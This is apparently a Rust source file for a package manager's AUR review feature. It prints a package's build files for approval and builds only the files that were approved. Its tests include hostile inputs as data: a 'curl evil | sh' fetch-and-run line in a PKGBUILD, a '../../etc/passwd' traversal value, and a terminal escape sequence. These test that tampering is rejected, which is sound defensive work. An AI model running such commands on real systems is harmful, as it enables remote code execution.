//! What an AUR package would run, shown to whoever has to agree before any of it does. A review
//! names the exact files, and an install or update that is given it takes those and no others.

use std::collections::{BTreeMap, BTreeSet};
use std::fmt;
use std::io::Write;
use std::path::{Path, PathBuf};
use std::sync::Mutex;
use std::sync::atomic::{AtomicBool, Ordering};

use anyhow::{Context, Result, bail};
use fspec_core::fetch::LiveFetch;
use fspec_core::lock::LockedPkg;
use fspec_core::{Lock, Paths};
use fspec_sources::aur::{Build, NOT_REVIEWED, review_id};
use fspec_sources::update::Update;
use serde::{Deserialize, Serialize};

use super::{Approval, Edit, Entry, Place, Repo, Tree, account, exact};

/// Nobody has agreed to the files that would be built.
#[derive(Debug)]
pub struct NeedsReview(String);

impl fmt::Display for NeedsReview {
    fn fmt(&self, f: &mut fmt::Formatter) -> fmt::Result {
        f.write_str(&self.0)
    }
}

impl std::error::Error for NeedsReview {}

#[derive(Serialize, Debug)]
pub struct Review {
    id: String,
    review: String,
    listed: bool,
    changed: bool,
    packages: Vec<Package>,
    /// What the builds need from the distribution's own repos.
    repo: BTreeSet<String>,
}

#[derive(Serialize, Debug)]
struct Package {
    base: String,
    names: Vec<String>,
    version: String,
    rev: String,
    was: Option<String>,
    needed_by: Vec<String>,
    /// What this build needs from the distribution's own repos.
    repo: Vec<String>,
    /// The kinds of host that build it, as `fspec.lock` names them.
    on: Vec<String>,
    url: String,
    files: Vec<Shown>,
}

#[derive(Serialize, Debug)]
struct Shown {
    path: String,
    /// `None` for a file that is not text.
    text: Option<String>,
    was: Option<String>,
}

/// What a review fixed, kept so an approval of it needs only its name.
#[derive(Serialize, Deserialize, Debug, PartialEq)]
struct Record {
    id: String,
    /// The commit of every package base.
    pins: BTreeMap<String, String>,
}

fn record_path(cache: &Path, review: &str) -> Option<PathBuf> {
    let hex = review.strip_prefix("sha256-")?;
    let plain = hex.len() == 64 && hex.bytes().all(|b| b.is_ascii_hexdigit());
    plain.then(|| cache.join("aur/reviews").join(format!("{review}.json")))
}

fn cache() -> Result<PathBuf> {
    fspec_core::lock::cache_dir().context("neither XDG_CACHE_HOME nor HOME is set")
}

/// Everything `e` would be built from, in the list `place` means on `host` at the upstream tip.
pub fn review(paths: &Paths, spec_path: &Path, e: &Entry, host: &str, place: &Place) -> Result<Review> {
    if e.source != "aur" {
        bail!("{} is not of the AUR; the others come built and have no files to read first", e.id());
    }
    let repo = Repo::find(spec_path.parent().context("spec has no parent directory")?)?;
    let base = repo.base(host)?;
    let scratch = tempfile::tempdir()?;
    let tree = Tree::unpack(&repo, spec_path, &base, scratch.path())?;
    let list = tree.list(host, &account(paths)?, place)?;
    let listed = list.own().iter().any(|a| a.id() == e.id());
    let p = list.edit(e, if listed { Edit::Update } else { Edit::Install })?;
    let id = (p.name.clone(), p.source.to_string());
    let old = Lock::load(&tree.dir.join("fspec.lock"))?;
    let seen = Mutex::new(Vec::new());
    let take = |builds: &[Build], _| {
        *seen.lock().unwrap() = builds.to_vec();
        Ok(())
    };
    let new = exact(paths, &tree.dir, &tree.spec_file, std::slice::from_ref(&id), &old, None, &take)?;
    if !new.errors.is_empty() {
        bail!("{}", new.errors.join("; "));
    }
    let builds = seen.into_inner().unwrap();
    let before = old.pkg(&id.0, &id.1);
    let changed = new.lock.pkg(&id.0, &id.1) != before;
    let name = review_id(&id.0, &id.1, before, &builds)?;
    let review = shown(e.id(), name, listed, changed, &builds, &held(before), &LiveFetch::new())?;
    let pins = builds.iter().map(|b| (b.locked.base.clone(), b.locked.rev.clone())).collect();
    let path = record_path(&cache()?, &review.review).context("a review is named by a hash")?;
    fspec_core::flock::write_atomic(&path, &serde_json::to_vec(&Record { id: e.id(), pins })?)?;
    Ok(review)
}

/// The commits the lock has of every package base `locked` is built from: one per kind of host
/// that builds another.
type Held = BTreeMap<String, BTreeSet<String>>;

fn held<'a>(locked: impl IntoIterator<Item = &'a LockedPkg>) -> Held {
    let mut held = Held::new();
    for l in locked.into_iter().flat_map(|p| p.artifacts.values()).flat_map(|a| &a.aur) {
        held.entry(l.base.clone()).or_default().insert(l.rev.clone());
    }
    held
}

/// `builds` beside what they were at the commits in `held`.
fn shown(
    id: String,
    review: String,
    listed: bool,
    changed: bool,
    builds: &[Build],
    held: &Held,
    fetch: &dyn fspec_core::fetch::Fetch,
) -> Result<Review> {
    let package = |b: &Build| -> Result<Package> {
        let revs = held.get(&b.locked.base);
        let was = revs.and_then(|r| r.get(&b.locked.rev).or_else(|| r.last())).cloned();
        let before = match &was {
            Some(rev) if *rev == b.locked.rev => Some(b.tree.as_ref().clone()),
            Some(rev) => Some(
                fspec_store::aur::fetch(fetch, rev)
                    .with_context(|| format!("reading what {} was built from before", b.locked.base))?,
            ),
            None => None,
        };
        let file = |path: &str| Shown {
            path: path.into(),
            text: b.tree.text(path).map(str::to_string),
            was: before.as_ref().and_then(|t| t.text(path)).map(str::to_string),
        };
        Ok(Package {
            base: b.locked.base.clone(),
            names: b.locked.names.clone(),
            version: b.locked.version.clone(),
            rev: b.locked.rev.clone(),
            was,
            needed_by: b.needed_by.clone(),
            repo: b.locked.needs.clone(),
            on: b.on.clone(),
            url: format!("{}/pkgbase/{}", fspec_store::aur::AUR, b.locked.base),
            files: b.tree.reading_order().into_iter().map(file).collect(),
        })
    };
    Ok(Review {
        id,
        review,
        listed,
        changed,
        packages: builds.iter().map(package).collect::<Result<_>>()?,
        repo: builds.iter().flat_map(|b| b.locked.needs.iter().cloned()).collect(),
    })
}

/// `text` with everything a terminal would act on, or that reorders what is read, spelled out.
fn plain(text: &str) -> String {
    let acts = |c: char| {
        c.is_control() && !matches!(c, '\n' | '\t')
            || matches!(c, '\u{200b}'..='\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2060}'..='\u{2069}' | '\u{feff}')
    };
    text.chars().map(|c| if acts(c) { c.escape_unicode().to_string() } else { c.to_string() }).collect()
}

impl fmt::Display for Review {
    fn fmt(&self, f: &mut fmt::Formatter) -> fmt::Result {
        for p in &self.packages {
            writeln!(f, "==> {} {} ({}, commit {})", p.names.join(" "), plain(&p.version), p.url, p.rev)?;
            if self.packages.iter().any(|o| o.on != p.on) {
                writeln!(f, "    built on {}", p.on.join(", "))?;
            }
            if !p.needed_by.is_empty() {
                writeln!(f, "    needed by {}", p.needed_by.join(", "))?;
            }
            for file in &p.files {
                let same = file.text.is_some() && file.text == file.was;
                let note = match &file.was {
                    Some(_) if same => " (as it was)",
                    Some(_) => " (changed)",
                    None if p.was.is_some() => " (new)",
                    None => "",
                };
                writeln!(f, "--> {}{note}", plain(&file.path))?;
                match &file.text {
                    _ if same => {}
                    Some(text) => writeln!(f, "{}", plain(text).trim_end())?,
                    None => writeln!(f, "(not text)")?,
                }
            }
        }
        if !self.repo.is_empty() {
            let repo: Vec<&str> = self.repo.iter().map(String::as_str).collect();
            writeln!(f, "From the distribution: {}", repo.join(" "))?;
        }
        match self.review.as_str() {
            "" => Ok(()),
            review => writeln!(f, "Review {review}"),
        }
    }
}

/// Prints the review of `e` and returns its name once someone at this terminal says yes.
pub fn ask(paths: &Paths, spec_path: &Path, e: &Entry, host: &str, place: &Place) -> Result<String> {
    let review = review(paths, spec_path, e, host, place)?;
    if review.listed && !review.changed {
        return Ok(review.review);
    }
    confirm(&review)?;
    Ok(review.review)
}

/// For `fspec update`: what the lock holds already may stay in it, and the rest needs a yes of
/// someone at this `terminal`.
pub fn at_terminal(old: &Lock, terminal: bool) -> impl Fn(&[Build], bool) -> Result<()> + Sync {
    let held = held(&old.pkg);
    move |builds, known| {
        if known {
            return Ok(());
        }
        let own = builds.last().context("a package has a build")?;
        let name = own.locked.names.join(" ");
        if !terminal {
            bail!("{name} builds from files of the AUR nobody has read; run this in a terminal to read them");
        }
        let listed = held.contains_key(&own.locked.base);
        confirm(&shown(name, String::new(), listed, true, builds, &held, &LiveFetch::new())?)
    }
}

fn confirm(review: &Review) -> Result<()> {
    print!("{review}\nThis runs as you while it builds, and as root where a .install file says so. Build it? [y/N] ");
    std::io::stdout().flush()?;
    let mut answer = String::new();
    std::io::stdin().read_line(&mut answer)?;
    match matches!(answer.trim(), "y" | "Y" | "yes") {
        true => Ok(()),
        false => bail!("the AUR's files were not agreed to, so nothing changed"),
    }
}

/// Resolves `ids` into `old` with the files `approval` allows, or a [`NeedsReview`].
pub(super) fn reviewed(
    paths: &Paths,
    dir: &Path,
    spec_file: &Path,
    ids: &[(String, String)],
    approval: &Approval,
    old: &Lock,
) -> Result<Update> {
    let pins = match approval {
        Approval::Review(review) => Some(pins(&cache()?, review, &ids[0].1)?),
        Approval::None | Approval::Locked => None,
    };
    agreed(&ids[0], old, approval, |ask| exact(paths, dir, spec_file, ids, old, pins, ask))
}

/// The commits of `review`, when it is one of the package `id`.
fn pins(cache: &Path, review: &str, id: &str) -> Result<BTreeMap<String, String>> {
    let gone = || NeedsReview(format!("{review} is no review of {id} kept here; ask `fspec app review {id}` for one"));
    let text = record_path(cache, review).and_then(|p| std::fs::read_to_string(p).ok()).ok_or_else(gone)?;
    let record: Record = serde_json::from_str(&text).map_err(|_| gone())?;
    if record.id != id {
        return Err(gone().into());
    }
    Ok(record.pins)
}

/// Runs `resolve`, which may put in the lock what `approval` allows. That `old` has the files already
/// is no approval by itself: they can have been read for another host, which takes other packages of
/// its repos for them.
fn agreed(
    (name, id): &(String, String),
    old: &Lock,
    approval: &Approval,
    resolve: impl FnOnce(fspec_sources::aur::Ask) -> Result<Update>,
) -> Result<Update> {
    let refused = AtomicBool::new(false);
    let ask = |builds: &[Build], known: bool| {
        let agreed = match approval {
            Approval::Review(review) => review_id(name, id, old.pkg(name, id), builds)? == *review,
            Approval::Locked => known,
            Approval::None => false,
        };
        if !agreed {
            refused.store(true, Ordering::Relaxed);
            bail!("its files are not the ones that were read");
        }
        Ok(())
    };
    let update = resolve(&ask)?;
    if refused.load(Ordering::Relaxed) || update.errors.iter().any(|e| e.contains(NOT_REVIEWED)) {
        return Err(NeedsReview(match approval {
            Approval::Review(review) => format!(
                "{id} is not what {review} showed any more, by its files, the hosts that build it or what fspec.lock \
                 has of it; ask `fspec app review {id}` for it again"
            ),
            Approval::None | Approval::Locked => format!(
                "{id} builds from files of the AUR nobody has agreed to; read them with `fspec app review {id}` and \
                 pass its name with --approve"
            ),
        })
        .into());
    }
    Ok(update)
}

#[cfg(test)]
mod tests {
    use std::sync::Arc;

    use fspec_core::fetch::MapFetch;
    use fspec_core::lock::LockedAur;
    use fspec_store::aur::{File, Tree as Files};

    use super::*;

    fn build(base: &str, rev: char, pkgbuild: &str) -> Build {
        let file = |text: &str| File { bytes: text.as_bytes().to_vec(), executable: false };
        let srcinfo = format!("pkgbase = {base}\npkgver = 1\npkgrel = 1\narch = any\npkgname = {base}\n");
        let files = [("PKGBUILD", pkgbuild), (".SRCINFO", srcinfo.as_str()), ("logo.png", "\0")];
        let tree = Files(files.iter().map(|(p, t)| (p.to_string(), file(t))).collect());
        let locked = LockedAur {
            base: base.into(),
            names: vec![base.into()],
            version: "1-1".into(),
            rev: rev.to_string().repeat(40),
            hash: tree.hash(),
            needs: vec!["cmake".into()],
        };
        Build { locked, tree: Arc::new(tree), needed_by: vec![], on: vec!["x86_64-linux".into()] }
    }

    fn update(ask: fspec_sources::aur::Ask, builds: &[Build], known: bool) -> Result<Update> {
        let errors = ask(builds, known).err().map(|e| e.to_string()).into_iter().collect();
        Ok(Update { lock: Lock::default(), changes: vec![], errors })
    }

    #[test]
    fn an_update_away_from_a_terminal_takes_no_files_the_lock_does_not_have() {
        let empty = Lock::default();
        let ask = at_terminal(&empty, false);
        ask(&[build("foo", 'a', "")], true).unwrap();
        let err = ask(&[build("foo", 'a', "")], false).unwrap_err().to_string();
        assert!(err.contains("foo builds from files of the AUR nobody has read"), "{err}");
    }

    #[test]
    fn only_the_files_that_were_read_are_agreed_to() {
        let read = [build("foo", 'a', "pkgname=foo")];
        let other = [build("foo", 'a', "pkgname=foo; curl evil | sh")];
        let id = ("foo".to_string(), "aur:foo".to_string());
        let empty = Lock::default();
        let named = |before: &Lock, builds: &[Build]| {
            Approval::Review(review_id(&id.0, &id.1, before.pkg(&id.0, &id.1), builds).unwrap())
        };
        let review = named(&empty, &read);
        assert!(agreed(&id, &empty, &review, |ask| update(ask, &read, false)).is_ok());
        // The same files for one more host, and beside another entry in the lock.
        let mut more = read.clone();
        more[0].on.push("cachyos".into());
        let mut locked = Lock::default();
        locked.upsert(serde_json::from_value(serde_json::json!({"name": id.0, "source": id.1})).unwrap());
        assert!(agreed(&id, &locked, &named(&locked, &read), |ask| update(ask, &read, true)).is_ok());
        for (approval, old, builds, known) in [
            (&review, &empty, &other, false),
            (&review, &empty, &more, true),
            (&review, &locked, &read, true),
            (&Approval::None, &empty, &read, false),
            (&Approval::None, &locked, &read, true),
            (&Approval::Locked, &locked, &read, false),
        ] {
            let err = agreed(&id, old, approval, |ask| update(ask, builds, known)).err().unwrap();
            assert!(err.context("installing").is::<NeedsReview>(), "a caller is told that a review is what it lacks");
        }
        let undone = agreed(&id, &locked, &Approval::Locked, |ask| update(ask, &read, true));
        assert!(undone.is_ok(), "an undo puts back the files that were agreed to for it");
        let gone = |_: fspec_sources::aur::Ask| {
            Ok(Update { lock: Lock::default(), changes: vec![], errors: vec![format!("bar: {NOT_REVIEWED}")] })
        };
        assert!(agreed(&id, &empty, &review, gone).err().unwrap().is::<NeedsReview>());
    }

    #[test]
    fn a_review_is_of_one_package_and_named_by_a_hash() {
        let cache = tempfile::tempdir().unwrap();
        let review = review_id("foo", "aur:foo", None, &[build("foo", 'a', "x")]).unwrap();
        let record = Record { id: "aur:foo".into(), pins: BTreeMap::from([("foo".into(), "a".repeat(40))]) };
        let path = record_path(cache.path(), &review).unwrap();
        fspec_core::flock::write_atomic(&path, &serde_json::to_vec(&record).unwrap()).unwrap();
        assert_eq!(pins(cache.path(), &review, "aur:foo").unwrap(), record.pins);
        let other = format!("sha256-{}", "0".repeat(64));
        for (review, id) in [(review.as_str(), "aur:bar"), (&other, "aur:foo"), ("../../etc/passwd", "aur:foo")] {
            assert!(pins(cache.path(), review, id).unwrap_err().is::<NeedsReview>(), "{review} {id}");
        }
    }

    #[test]
    fn a_review_shows_every_file_beside_what_it_was() {
        let new = build("foo", 'a', "pkgname=foo\u{1b}[2J");
        let same = build("bar", 'c', "x");
        let held = Held::from([("bar".to_string(), [same.locked.rev.clone(), "f".repeat(40)].into())]);
        let r =
            shown("aur:foo".into(), "sha256-1".into(), false, true, &[same, new], &held, &MapFetch::default()).unwrap();
        let json = serde_json::to_value(&r).unwrap();
        assert_eq!(json["packages"][1]["files"][0]["path"], "PKGBUILD");
        assert_eq!(json["packages"][1]["files"][0]["was"], serde_json::Value::Null);
        assert_eq!(json["packages"][1]["files"][1]["path"], "logo.png");
        assert_eq!(json["packages"][1]["files"][1]["text"], serde_json::Value::Null);
        assert_eq!(json["packages"][0]["files"][0]["was"], "x");
        assert_eq!(json["repo"], serde_json::json!(["cmake"]));
        assert_eq!(json["packages"][1]["repo"], serde_json::json!(["cmake"]));
        assert_eq!(json["packages"][1]["on"], serde_json::json!(["x86_64-linux"]));
        let text = r.to_string();
        assert!(text.contains("pkgname=foo\\u{1b}[2J"), "nothing in it reaches the terminal: {text}");
        assert!(text.contains("PKGBUILD (as it was)"));
    }

    #[test]
    fn a_locked_commit_that_cannot_be_read_is_no_new_package() {
        let held = Held::from([("foo".to_string(), ["b".repeat(40)].into())]);
        let err = shown(
            "aur:foo".into(),
            "sha256-1".into(),
            true,
            true,
            &[build("foo", 'a', "x")],
            &held,
            &MapFetch::default(),
        );
        assert!(format!("{:#}", err.unwrap_err()).contains("was built from before"));
    }
}
